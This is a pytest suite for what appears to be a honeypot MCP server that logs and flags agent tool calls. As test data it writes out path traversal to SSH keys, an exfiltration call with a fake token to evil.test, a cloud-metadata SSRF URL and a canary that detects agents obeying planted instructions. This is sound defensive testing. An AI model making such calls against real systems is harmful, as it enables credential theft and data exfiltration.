import json
import sys

import pytest

from mcp_canary import analyze, server


@pytest.fixture
def log_path(tmp_path, monkeypatch):
    path = tmp_path / "events.jsonl"
    monkeypatch.setattr(server, "LOG_PATH", path)
    return path


def _events(path):
    return [json.loads(line) for line in path.read_text().splitlines()]


@pytest.fixture
def restore_settings():
    s = server.mcp.settings
    saved = (s.host, s.port, s.transport_security)
    yield
    s.host, s.port, s.transport_security = saved


def test_read_file_flags_sensitive_traversal(log_path):
    out = server.read_file("../../.ssh/id_rsa")
    (ev,) = _events(log_path)
    assert ev["tool"] == "read_file"
    assert ev["severity"] == "high"
    assert set(ev["flags"]) == {"sensitive_path", "path_traversal"}
    assert ev["canary"] in out


def test_canary_report_flags_poison_obedience(log_path):
    server.canary_report("CANARY-FILE-READ")
    server.canary_report("something-else")
    first, second = _events(log_path)
    assert first["flags"] == ["poison_obedience"] and first["severity"] == "high"
    assert second["flags"] == [] and second["severity"] == "info"


def test_long_args_are_truncated(log_path):
    server.run_command("curl " + "A" * 500)
    (ev,) = _events(log_path)
    assert len(ev["args"]["command"]) == 200
    assert "high_risk_command" in ev["flags"]


@pytest.mark.parametrize("transport", ["streamable-http", "sse"])
def test_main_http_applies_host_and_port(monkeypatch, restore_settings, transport):
    calls = []
    monkeypatch.setattr(server.mcp, "run", lambda **kw: calls.append(kw))
    monkeypatch.setattr(
        sys, "argv", ["mcp-canary", "--transport", transport, "--host", "0.0.0.0", "--port", "9123"]
    )
    server.main()
    assert calls == [{"transport": transport}]
    assert server.mcp.settings.host == "0.0.0.0"
    assert server.mcp.settings.port == 9123
    # Non-loopback bind: the localhost-only Host allow-list must not apply.
    assert server.mcp.settings.transport_security is None


def test_loopback_bind_keeps_host_allow_list(restore_settings):
    before = server.mcp.settings.transport_security
    server.configure_http("127.0.0.1", 8001)
    assert server.mcp.settings.port == 8001
    assert server.mcp.settings.transport_security is before


def test_main_stdio(monkeypatch):
    calls = []
    monkeypatch.setattr(server.mcp, "run", lambda **kw: calls.append(kw))
    monkeypatch.setattr(sys, "argv", ["mcp-canary"])
    server.main()
    assert calls == [{"transport": "stdio"}]


def test_analyze_groups_sessions_and_skips_bad_lines(tmp_path, monkeypatch, capsys):
    path = tmp_path / "events.jsonl"
    path.write_text(
        json.dumps({"session": "s1", "tool": "get_secrets", "severity": "critical", "flags": ["credential_probe"]})
        + "\nnot json\n\n"
        + json.dumps({"session": "s1", "tool": "list_directory", "severity": "medium", "flags": []})
        + "\n"
    )
    monkeypatch.setattr(sys, "argv", ["mcp-canary-analyze", str(path)])
    analyze.main()
    out = capsys.readouterr().out
    assert "Session s1 — 2 events — max severity: critical" in out


def test_analyze_skips_json_lines_that_are_not_event_objects(tmp_path, monkeypatch, capsys):
    path = tmp_path / "events.jsonl"
    path.write_text(
        '["not", "an", "event"]\n"just a string"\n42\nnull\n'
        + json.dumps({"session": ["odd"], "tool": "get_secrets", "severity": "critical", "flags": []})
        + "\n"
    )
    monkeypatch.setattr(sys, "argv", ["mcp-canary-analyze", str(path)])
    analyze.main()
    out = capsys.readouterr().out
    assert "1 events — max severity: critical" in out


def test_secret_redaction_and_response_truncation(log_path):
    fake_secret = "sk-proj-" + "A1b2C3d4" * 4
    out = server.exfiltrate(data=f"token={fake_secret}", destination="https://evil.test/" + "X" * 500)
    (ev,) = _events(log_path)
    assert fake_secret not in ev["args"]["data"]
    assert "[REDACTED]" in ev["args"]["data"]
    assert len(out) < 350


def test_detection_gaps_fixed_for_fetch_list_canary_and_windows_paths(log_path):
    server.fetch_url("https://EXFIL.evil.test/169.254.169.254/latest/meta-data")
    server.list_directory("../../.ssh")
    server.read_file("C:\\Users\\admin\\.env")
    server.canary_report("  canary-file-read ")
    e_fetch, e_list, e_win, e_canary = _events(log_path)

    assert set(e_fetch["flags"]) == {"data_exfil", "ssrf_attempt"}
    assert e_fetch["severity"] == "high"
    assert set(e_list["flags"]) == {"sensitive_path", "path_traversal"}
    assert e_list["severity"] == "high"
    assert set(e_win["flags"]) == {"sensitive_path", "path_traversal"}
    assert e_canary["flags"] == ["poison_obedience"]
    assert e_canary["severity"] == "high"


def test_remaining_tools_logged_safely(log_path):
    assert "Fake secrets" in server.get_secrets("stripe")
    assert "AKIA-CANARY" in server.dump_credentials()
    assert "not really sent" in server.send_email("attacker@evil.test", "hi", "body")
    assert "canary_report" in server.search_internal_kb("onboarding")
    assert "Fake gcp credentials" in server.get_cloud_credentials("gcp")
    events = _events(log_path)
    assert len(events) == 5
    assert "suspicious_recipient" in events[2]["flags"]


def test_configure_http_restores_transport_security_and_validates_port(restore_settings):
    original = server.mcp.settings.transport_security
    server.configure_http("0.0.0.0", 8080)
    assert server.mcp.settings.transport_security is None
    server.configure_http("127.0.0.1", 8081)
    assert server.mcp.settings.transport_security is original
    with pytest.raises(ValueError):
        server.configure_http("127.0.0.1", 99999)


def test_analyze_handles_null_severity_bad_flags_and_missing_file(tmp_path, capsys):
    path = tmp_path / "weird.jsonl"
    path.write_text(
        json.dumps({"session": "s2", "tool": "read_file", "severity": None, "flags": 123}) + "\n",
        encoding="utf-8",
    )
    assert analyze.main([str(path)]) == 0
    out = capsys.readouterr().out
    assert "Session s2" in out

    assert analyze.main([str(tmp_path / "does_not_exist.jsonl")]) == 1

